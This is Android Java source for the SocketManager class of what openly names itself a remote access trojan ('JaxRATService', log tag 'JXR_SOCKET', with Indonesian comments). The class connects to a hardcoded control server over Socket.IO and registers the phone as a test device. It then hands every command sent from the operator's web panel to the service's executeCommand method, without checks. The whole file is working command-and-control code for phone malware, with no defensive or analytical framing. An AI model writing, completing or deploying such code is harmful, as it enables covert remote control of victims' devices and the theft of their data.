package com.ezax.agent;

import android.util.Log;
import io.socket.client.IO;
import io.socket.client.Socket;
import io.socket.emitter.Emitter;
import java.net.URISyntaxException;

public class SocketManager {
    private static Socket mSocket;
    private static final String SERVER_URL = "http://192.168.1.58:5000"; 

    public static void connect(final JaxRATService service) {
        try {
            mSocket = IO.socket(SERVER_URL);
            
            mSocket.on(Socket.EVENT_CONNECT, new Emitter.Listener() {
                @Override
                public void call(Object... args) {
                    Log.d("JXR_SOCKET", "Terhubung ke Server JXR!");
                    mSocket.emit("device_connect", "HP-TEST-01");
                }
            });

            mSocket.on("kirim_perintah_dari_web", new Emitter.Listener() {
                @Override
                public void call(Object... args) {
                    // Pastiin data gak null
                    if (args.length > 0 && args[0] != null) {
                        String data = args[0].toString();
                        Log.d("JXR_SOCKET", "Perintah Masuk: " + data);
                        service.executeCommand(data);
                    }
                }
            });

            mSocket.connect();
        } catch (URISyntaxException e) {
            Log.e("JXR_SOCKET", "URL Error", e);
        }
    }

    public static void disconnect() {
        if (mSocket != null) {
            mSocket.disconnect();
            mSocket.off();
        }
    }
}
